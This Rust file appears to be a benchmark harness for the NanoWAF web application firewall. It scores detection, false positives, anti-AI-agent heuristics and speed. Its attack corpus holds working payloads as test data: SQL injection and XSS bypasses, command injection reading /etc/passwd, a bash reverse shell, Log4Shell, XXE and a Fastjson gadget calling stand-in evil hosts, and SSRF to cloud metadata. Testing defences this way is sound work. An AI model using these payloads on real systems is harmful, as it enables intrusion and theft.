use crate::config::AppConfig;
use crate::pipeline::NanoWafCore;
use crate::types::{Action, RequestContext};
use std::collections::HashMap;
use std::path::Path;
use std::time::Instant;

fn make_req(
    ip: &str,
    method: &str,
    path: &str,
    query: &str,
    headers: &[(&str, &str)],
    body: &str,
) -> RequestContext {
    let mut header_map = HashMap::new();
    let mut headers_vec = Vec::new();
    for (k, v) in headers {
        header_map.insert(k.to_ascii_lowercase(), (*v).to_string());
        headers_vec.push(((*k).to_string(), (*v).to_string()));
    }
    let raw_uri = if query.is_empty() {
        path.to_string()
    } else {
        format!("{path}?{query}")
    };
    RequestContext {
        request_id: uuid::Uuid::new_v4().to_string(),
        client_ip: ip.to_string(),
        method: method.to_string(),
        raw_uri,
        path: path.to_string(),
        query: query.to_string(),
        version: "HTTP/1.1".to_string(),
        headers: headers_vec,
        header_map,
        body: body.as_bytes().to_vec(),
        route_name: "bench".to_string(),
        upstream: "http://127.0.0.1:3000".to_string(),
    }
}

pub fn run_benchmark(blazehttp_dir: Option<&Path>, iterations: usize) {
    println!("==================================================================");
    println!(" NanoWAF — AST Semantic, Anti-AI-Agent & Speed Benchmark");
    println!("==================================================================\n");

    let core = NanoWafCore::new(AppConfig::default());

    // 1. Web & API Attack + Advanced Bypass Corpus (L0 + Canonicalization DAG + L1 AST + External Rules)
    let padded_sqli = format!("{} ' OR (7^3)=4--", "a".repeat(20_000));
    let b64_json_unicode = "eyJwYXlsb2FkIjoiXHUwMDNjXHUwMDczXHUwMDYzXHUwMDcyXHUwMDY5XHUwMDcwXHUwMDc0XHUwMDNlYWxlcnQoMSlcdTAwM2Mvc2NyaXB0XHUwMDNlIn0=";
    let web_attacks: Vec<(&str, RequestContext)> = vec![
        ("SQLi basic tautology", make_req("10.0.1.1", "GET", "/api/users", "id=1' OR 1=1--", &[], "")),
        ("SQLi MySQL inline comment", make_req("10.0.1.2", "GET", "/api/users", "id=1'/*!50000UNION*//*!50000SELECT*/1,2,3#", &[], "")),
        ("SQLi scientific notation bypass", make_req("10.0.1.3", "GET", "/api/item", "id=1e0UNION+SELECT+1,2,3--", &[], "")),
        ("SQLi double URL-encoded", make_req("10.0.1.4", "GET", "/api/users", "id=%2527%2520OR%25201%253D1--", &[], "")),
        ("SQLi Base64 wrapped", make_req("10.0.1.5", "POST", "/api/search", "", &[("content-type", "application/json")], r#"{"token":"JyBPUiAxPTEtLQ=="}"#)),
        ("SQLi Postgres COPY PROGRAM", make_req("10.0.1.6", "GET", "/api/q", "id=1;COPY+t+FROM+PROGRAM+'id'--", &[], "")),
        ("SQLi time-based blind", make_req("10.0.1.7", "GET", "/api/q", "id=1'+AND+SLEEP(5)#", &[], "")),
        ("SQL AST constant-folding tautology", make_req("10.0.1.29", "GET", "/api/q", "id='+OR+(3-2)=(5-4)--", &[], "")),
        ("SQL AST concat/reverse tautology", make_req("10.0.1.30", "GET", "/api/q", "id='+OR+CONCAT('a','b')=REVERSE('ba')--", &[], "")),
        ("SQL AST >16KB padding bypass", make_req("10.0.1.33", "POST", "/api/q", "", &[("content-type", "text/plain")], &padded_sqli)),
        ("SQLi HPP split parameter bypass", make_req("10.0.1.34", "GET", "/api/q", "id=1'+UNION&id=SELECT+1,2--", &[], "")),
        ("SQLi JSON duplicate-key shadowing", make_req("10.0.1.35", "POST", "/api/q", "", &[("content-type", "application/json")], r#"{"id":"' OR 1=1--","id":"1"}"#)),
        ("XSS script tag", make_req("10.0.1.8", "POST", "/api/comment", "", &[("content-type", "application/json")], r#"{"text":"<script>alert(1)</script>"}"#)),
        ("XSS DAG Base64->JSON->Unicode", make_req("10.0.1.36", "GET", "/api/data", &format!("blob={b64_json_unicode}"), &[], "")),
        ("XSS UTF-7 encoding bypass", make_req("10.0.1.37", "GET", "/api/search", "q=+/v8+ADw-script+AD4-alert(1)+ADw-/script+AD4-", &[], "")),
        ("XSS semicolon-less HTML5 entity", make_req("10.0.1.38", "GET", "/api/search", "q=%26%23x3cscript%26%23x3ealert(1)%26%23x3c/script%26%23x3e", &[], "")),
        ("XSS bracket call without = or <", make_req("10.0.1.39", "GET", "/api/search", "name=top%5B%27%5Cu%7B0061%7D%5Cu%7B006c%7D%5Cu%7B0065%7D%5Cu%7B0072%7D%5Cu%7B0074%7D%27%5D%281%29", &[], "")),
        ("XSS quote-trapped '>' in attr", make_req("10.0.1.40", "GET", "/api/search", r#"q=<a title="a>b" onclick=alert(1)>x</a>"#, &[], "")),
        ("JS AST fromCharCode arithmetic", make_req("10.0.1.31", "POST", "/api/comment", "", &[("content-type", "application/json")], r#"{"text":"eval(String.fromCharCode(90+7,108,101,114,116,40,49,41))"}"#)),
        ("JS AST atob + concat deobf", make_req("10.0.1.32", "POST", "/api/comment", "", &[("content-type", "application/json")], r#"{"text":"setTimeout(atob('YWxl' + 'cnQoMSk='))"}"#)),
        ("XSS SVG onload", make_req("10.0.1.9", "GET", "/search", "q=<svg/onload=alert(document.cookie)>", &[], "")),
        ("XSS attribute breakout", make_req("10.0.1.10", "GET", "/search", "q=\" autofocus onfocus=\"alert(1)", &[], "")),
        ("XSS javascript URI", make_req("10.0.1.11", "GET", "/redirect", "next=javascript:alert(1)", &[], "")),
        ("RCE semicolon cat passwd", make_req("10.0.1.12", "GET", "/api/ping", "host=127.0.0.1;cat+/etc/passwd", &[], "")),
        ("RCE IFS whitespace bypass", make_req("10.0.1.13", "GET", "/api/ping", "host=127.0.0.1;cat${IFS}/etc/passwd", &[], "")),
        ("RCE brace expansion bypass", make_req("10.0.1.41", "GET", "/api/ping", "host=127.0.0.1;{cat,/etc/passwd}", &[], "")),
        ("RCE bash /dev/tcp revshell", make_req("10.0.1.14", "POST", "/api/run", "", &[("content-type", "application/json")], r#"{"cmd":"bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"}"#)),
        ("RCE wildcard obfuscation", make_req("10.0.1.15", "GET", "/api/ping", "host=x;/???/c?t+/???/p?sswd", &[], "")),
        ("Path traversal ../../etc/passwd", make_req("10.0.1.16", "GET", "/files", "f=../../../etc/passwd", &[], "")),
        ("Path query-key double-encoded WEB-INF", make_req("10.0.1.42", "GET", "/static", "/%2557EB-INF/web.xml", &[], "")),
        ("LFI php://filter wrapper", make_req("10.0.1.17", "GET", "/view", "p=php://filter/convert.base64-encode/resource=index.php", &[], "")),
        ("SSTI Jinja2 subclasses", make_req("10.0.1.18", "POST", "/render", "", &[("content-type", "application/json")], r#"{"name":"{{''.__class__.__mro__[1].__subclasses__()}}"}"#)),
        ("Log4Shell nested obfuscated", make_req("10.0.1.19", "GET", "/", "", &[("user-agent", "${${lower:j}ndi:${::-l}dap://evil.test/x}")], "")),
        ("XXE external entity", make_req("10.0.1.20", "POST", "/xml", "", &[("content-type", "application/xml")], r#"<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>"#)),
        ("XXE external DTD without ENTITY", make_req("10.0.1.43", "POST", "/xml", "", &[("content-type", "application/xml")], r#"<?xml version="1.0"?><!DOCTYPE syscode SYSTEM "http://evil.test/dtd"><M/>"#)),
        ("Fastjson @type RCE gadget", make_req("10.0.1.21", "POST", "/api/json", "", &[("content-type", "application/json")], r#"{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"ldap://evil/a"}"#)),
        ("Python YAML deserialization", make_req("10.0.1.22", "POST", "/api/yaml", "", &[("content-type", "text/plain")], "!!python/object/apply:os.system ['id']")),
        ("SSRF AWS IMDS", make_req("10.0.1.23", "POST", "/api/fetch", "", &[("content-type", "application/json")], r#"{"url":"http://169.254.169.254/latest/meta-data/"}"#)),
        ("SSRF Hex IP 0x7f000001", make_req("10.0.1.24", "POST", "/api/fetch", "", &[("content-type", "application/json")], r#"{"url":"http://0x7f000001:8080/admin"}"#)),
        ("SSRF Decimal IP 2130706433", make_req("10.0.1.25", "POST", "/api/fetch", "", &[("content-type", "application/json")], r#"{"url":"http://2130706433/secret"}"#)),
        ("SSRF IPv6-mapped loopback", make_req("10.0.1.26", "POST", "/api/fetch", "", &[("content-type", "application/json")], r#"{"url":"http://[::ffff:127.0.0.1]/internal"}"#)),
        ("SSRF nip.io DNS rebinding", make_req("10.0.1.44", "POST", "/api/fetch", "", &[("content-type", "application/json")], r#"{"url":"http://127.0.0.1.nip.io/secret"}"#)),
        ("GraphQL deep nesting abuse", make_req("10.0.1.27", "POST", "/graphql", "", &[("content-type", "application/json")], r#"{"query":"{a{b{c{d{e{f{g{h{i{j{k{l}}}}}}}}}}}}"}"#)),
        ("HTTP CL.TE request smuggling", make_req("10.0.1.28", "POST", "/", "", &[("content-length", "12"), ("transfer-encoding", "chunked")], "0\r\n\r\n")),
    ];

    let mut web_caught = 0usize;
    for (name, req) in &web_attacks {
        let d = core.inspect_request(req);
        if d.action != Action::Allow {
            web_caught += 1;
        } else {
            println!("  [MISSED WEB] {name}");
        }
    }
    println!(
        "[1] L0+L1 Web Attacks Detected : {}/{} ({:.1}%)",
        web_caught,
        web_attacks.len(),
        (web_caught as f64 / web_attacks.len() as f64) * 100.0
    );

    // 2. Benign Traffic False-Positive Check (Hardened Zero-FP Corpus)
    let benign_reqs: Vec<(&str, RequestContext)> = vec![
        ("English prose with select/or", make_req("10.0.2.1", "POST", "/api/chat", "", &[("content-type", "application/json")], r#"{"msg":"Please select a subscription plan or contact support for help."}"#)),
        ("Chinese product comment", make_req("10.0.2.2", "POST", "/api/review", "", &[("content-type", "application/json")], r#"{"comment":"这个Rust网关速度很快，延迟不到1毫秒，推荐大家试试！"}"#)),
        ("Apostrophe surname O'Reilly", make_req("10.0.2.3", "POST", "/api/profile", "", &[("content-type", "application/json")], r#"{"name":"Tim O'Reilly","bio":"Author & publisher"}"#)),
        ("Math comparison text", make_req("10.0.2.4", "POST", "/api/notes", "", &[("content-type", "application/json")], r#"{"body":"When x < 10 and y > 2, return x + y."}"#)),
        ("Math tautology prose", make_req("10.0.2.7", "GET", "/api/msg", "msg=1%20and%201=1%20is%20a%20very%20basic%20mathematical%20operation", &[], "")),
        ("Markdown underline + math", make_req("10.0.2.8", "POST", "/2", "", &[("content-type", "application/x-www-form-urlencoded")], "code=Inline+Math%0D%0A------------------%0D%0AInline+math+has+1+or+2+forms+and+a%26amp%3Bb")),
        ("Packed bot telemetry blob", make_req("10.0.2.9", "POST", "/telemetry", "", &[("content-type", "application/json")], r#"{"sensor_data":"|nc>oLjPc).#ka0vw7yOwc7W$rAvM6lYO)^1wClrp*IH|e3>M{jD$!S~"}"#)),
        ("Chrome omnibox incomplete <script", make_req("10.0.2.10", "GET", "/complete/search", "q=1%3Cscript", &[], "")),
        ("Benign javascript:void 0 href", make_req("10.0.2.11", "POST", "/analytics", "", &[("content-type", "application/json")], r#"{"href":"javascript:void 0;"}"#)),
        ("React JSX onClick callback", make_req("10.0.2.12", "POST", "/demo", "", &[("content-type", "application/json")], r#"{"tsx":"<a onClick={(e) => e.preventDefault()}>Hover</a>"}"#)),
        ("SQL tutorial search query", make_req("10.0.2.13", "GET", "/search", "q=SELECT+*+FROM+users+WHERE+users.slug+%3D+%27user411%27+LIMIT+1%3B", &[], "")),
        ("Normal external URL", make_req("10.0.2.5", "POST", "/api/bookmark", "", &[("content-type", "application/json")], r#"{"url":"https://docs.rs/hyper/latest/hyper/"}"#)),
        ("Normal GraphQL query", make_req("10.0.2.6", "POST", "/graphql", "", &[("content-type", "application/json")], r#"{"query":"{ viewer { login repositories(first: 5) { nodes { name } } } }"}"#)),
    ];

    let mut fp_count = 0usize;
    for (name, req) in &benign_reqs {
        let d = core.inspect_request(req);
        if d.action != Action::Allow {
            fp_count += 1;
            println!("  [FALSE POSITIVE] {name} -> {} ({:?})", d.reason, d.findings);
        }
    }
    println!(
        "[2] Benign False Positives     : {}/{} ({:.2}% FPR)",
        fp_count,
        benign_reqs.len(),
        (fp_count as f64 / benign_reqs.len() as f64) * 100.0
    );

    // 3. L2 External AI Agent Offense Scenarios
    let mut l2_pass = 0usize;
    let l2_total = 4usize;

    let mut deceived = false;
    for q in [
        "id=' OR 1=1--",
        "id=%27%20UNION%20SELECT%201--",
        "id=1'/**/AND/**/SLEEP(5)#",
    ] {
        let d = core.inspect_request(&make_req("10.9.9.1", "GET", "/api/items", q, &[], ""));
        if d.action == Action::Deceive && d.tarpit_ms > 0 {
            deceived = true;
        }
    }
    if deceived {
        l2_pass += 1;
    } else {
        println!("  [MISSED L2] AI Mutation Loop");
    }

    let mut idor_caught = false;
    for id in 1..=26 {
        let p = format!("/api/orders/{id}");
        let d = core.inspect_request(&make_req("10.9.9.2", "GET", &p, "", &[], ""));
        if d.findings
            .iter()
            .any(|f| f.rule_id == "L2-AGENT-SLOW-IDOR")
        {
            idor_caught = true;
        }
    }
    if idor_caught {
        l2_pass += 1;
    } else {
        println!("  [MISSED L2] Slow IDOR Enum");
    }

    let hp_d = core.inspect_request(&make_req("10.9.9.3", "GET", "/.env", "", &[], ""));
    if hp_d.findings.iter().any(|f| f.rule_id == "L2-HONEYPOT-HIT") {
        l2_pass += 1;
    } else {
        println!("  [MISSED L2] Honeypot");
    }

    // Quorum-hardened 0-day parameter profiler (requires >= 3 distinct benign clients)
    for i in 1..=35 {
        let q = format!("uid={i}");
        let client_ip = format!("10.9.8.{}", (i % 5) + 1);
        let _ = core.inspect_request(&make_req(&client_ip, "GET", "/api/profile", &q, &[], ""));
    }
    let zd = core.inspect_request(&make_req(
        "10.9.9.5",
        "GET",
        "/api/profile",
        "uid=novel_zero_day_payload_with_unseen_braces_{{{[[[;;;%%%^^^&&&]]]",
        &[],
        "",
    ));
    if zd.action != Action::Allow
        && zd
            .findings
            .iter()
            .any(|f| f.rule_id == "L2-PROFILER-0DAY")
    {
        l2_pass += 1;
    } else {
        println!("  [MISSED L2] 0-Day Parameter Profiler (action={:?})", zd.action);
    }
    println!(
        "[3] L2 Anti-AI-Agent Defenses  : {l2_pass}/{l2_total} ({:.1}%)",
        (l2_pass as f64 / l2_total as f64) * 100.0
    );

    // 4. Pure Engine Micro-Benchmark
    let perf_core = NanoWafCore::new(AppConfig::default());
    let sample_clean = make_req(
        "192.0.2.10",
        "POST",
        "/api/v1/articles",
        "page=2&sort=desc",
        &[
            ("content-type", "application/json"),
            (
                "user-agent",
                "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36",
            ),
            ("accept-language", "en-US,en;q=0.9"),
        ],
        r#"{"title":"Rust Async Gateway","author":"Alice","tags":["rust","waf","security"]}"#,
    );

    let n = iterations.max(100);
    let mut lats = Vec::with_capacity(n);
    let wall_start = Instant::now();
    for _ in 0..n {
        let t0 = Instant::now();
        let _ = perf_core.inspect_request(&sample_clean);
        lats.push(t0.elapsed().as_nanos() as u64);
    }
    let wall_secs = wall_start.elapsed().as_secs_f64();
    lats.sort_unstable();
    let p50_us = lats[n * 50 / 100] as f64 / 1000.0;
    let p95_us = lats[n * 95 / 100] as f64 / 1000.0;
    let p99_us = lats[n * 99 / 100] as f64 / 1000.0;
    let rps = n as f64 / wall_secs;

    println!("\n[4] Single-Core Inspection Performance ({n} clean Web requests):");
    println!("    Throughput : {:.0} req/s", rps);
    println!(
        "    Latency    : P50 = {:.1} μs | P95 = {:.1} μs | P99 = {:.1} μs",
        p50_us, p95_us, p99_us
    );

    // 5. Optional BlazeHTTP Real Corpus Evaluation
    if let Some(dir) = blazehttp_dir {
        run_blazehttp_eval(dir);
    }
}

fn run_blazehttp_eval(root: &Path) {
    println!(
        "\n[5] BlazeHTTP Real Corpus Evaluation ({}):",
        root.display()
    );
    let mut cfg = AppConfig::default();
    cfg.l2_agent.enabled = false;
    let core = NanoWafCore::new(cfg);

    let mut white_total = 0usize;
    let mut white_fp = 0usize;
    let mut black_total = 0usize;
    let mut black_tp = 0usize;
    let mut fp_by_rule: HashMap<String, usize> = HashMap::new();
    let mut fp_samples: HashMap<String, String> = HashMap::new();
    let mut missed_black_samples: Vec<String> = Vec::new();

    let mut stack = vec![root.to_path_buf()];
    let t0 = Instant::now();

    while let Some(dir) = stack.pop() {
        let Ok(entries) = std::fs::read_dir(&dir) else {
            continue;
        };
        for entry in entries.flatten() {
            let path = entry.path();
            if path.is_dir() {
                stack.push(path);
                continue;
            }
            let pstr = path.to_string_lossy().to_ascii_lowercase();
            let is_black = pstr.ends_with(".black");
            let is_white = pstr.ends_with(".white");
            if !is_black && !is_white {
                continue;
            }
            let Ok(raw) = std::fs::read(&path) else {
                continue;
            };
            let Some(req) = parse_raw_http_request(&raw) else {
                continue;
            };
            let decision = core.inspect_request(&req);
            let blocked = decision.action != Action::Allow;
            if is_black {
                black_total += 1;
                if blocked {
                    black_tp += 1;
                } else if missed_black_samples.len() < 30 {
                    let body_preview = String::from_utf8_lossy(&req.body);
                    let snippet = format!(
                        "{} {} | body={}",
                        req.method,
                        crate::normalize::truncate(&req.raw_uri, 120),
                        crate::normalize::truncate(&body_preview.replace('\n', " "), 120)
                    );
                    missed_black_samples.push(snippet);
                }
            } else {
                white_total += 1;
                if blocked {
                    white_fp += 1;
                    for f in &decision.findings {
                        let key = format!(
                            "{} @ {}",
                            f.rule_id,
                            f.location.split('.').next().unwrap_or("?")
                        );
                        *fp_by_rule.entry(key.clone()).or_insert(0) += 1;
                        fp_samples.entry(key).or_insert_with(|| {
                            format!(
                                "{} -> {} ({:?})",
                                f.location, f.matched_sample, f.token_trace
                            )
                        });
                    }
                }
            }
        }
    }

    let elapsed = t0.elapsed().as_secs_f64();
    let total = black_total + white_total;
    if total == 0 {
        println!(
            "    No BlazeHTTP white/black HTTP sample files found under {}",
            root.display()
        );
        return;
    }
    let tpr = if black_total > 0 {
        black_tp as f64 / black_total as f64 * 100.0
    } else {
        0.0
    };
    let fpr = if white_total > 0 {
        white_fp as f64 / white_total as f64 * 100.0
    } else {
        0.0
    };
    let acc = (black_tp + (white_total - white_fp)) as f64 / total as f64 * 100.0;
    println!(
        "    Total Samples  : {total} (Black: {black_total}, White: {white_total}) in {:.2}s ({:.0} req/s)",
        elapsed,
        total as f64 / elapsed.max(0.001)
    );
    println!("    Detection Rate : {:.2}% ({}/{})", tpr, black_tp, black_total);
    println!("    False Positive : {:.2}% ({}/{})", fpr, white_fp, white_total);
    println!("    Accuracy       : {:.2}%", acc);

    if std::env::var("NANOWAF_BENCH_DIAG").is_ok() {
        let mut sorted_fp: Vec<_> = fp_by_rule.into_iter().collect();
        sorted_fp.sort_by(|a, b| b.1.cmp(&a.1));
        println!("\n    --- Top False Positive Rules ---");
        for (k, c) in sorted_fp.iter().take(15) {
            println!(
                "    {:>4}x  {}  | e.g. {}",
                c,
                k,
                fp_samples.get(k).cloned().unwrap_or_default()
            );
        }
        println!("\n    --- Sample Missed Black Attacks (first 25) ---");
        for s in missed_black_samples.iter().take(25) {
            println!("    MISS: {s}");
        }
    }
}

fn parse_raw_http_request(raw: &[u8]) -> Option<RequestContext> {
    let text = String::from_utf8_lossy(raw);
    let (head, body) = text
        .split_once("\r\n\r\n")
        .or_else(|| text.split_once("\n\n"))
        .unwrap_or((&text, ""));
    let mut lines = head.lines();
    let req_line = lines.next()?.trim();
    let mut parts = req_line.split_whitespace();
    let method = parts.next()?.to_string();
    let raw_uri = parts.next()?.to_string();
    let version = parts.next().unwrap_or("HTTP/1.1").to_string();

    let (path, query) = match raw_uri.split_once('?') {
        Some((p, q)) => (p.to_string(), q.to_string()),
        None => (raw_uri.clone(), String::new()),
    };

    let mut headers_vec = Vec::new();
    let mut header_map = HashMap::new();
    for line in lines {
        if let Some((k, v)) = line.split_once(':') {
            let ks = k.trim().to_string();
            let vs = v.trim().to_string();
            header_map.insert(ks.to_ascii_lowercase(), vs.clone());
            headers_vec.push((ks, vs));
        }
    }

    Some(RequestContext {
        request_id: "blaze".into(),
        client_ip: "127.0.0.1".into(),
        method,
        raw_uri,
        path,
        query,
        version,
        headers: headers_vec,
        header_map,
        body: body.as_bytes().to_vec(),
        route_name: "blaze".into(),
        upstream: "http://127.0.0.1:80".into(),
    })
}
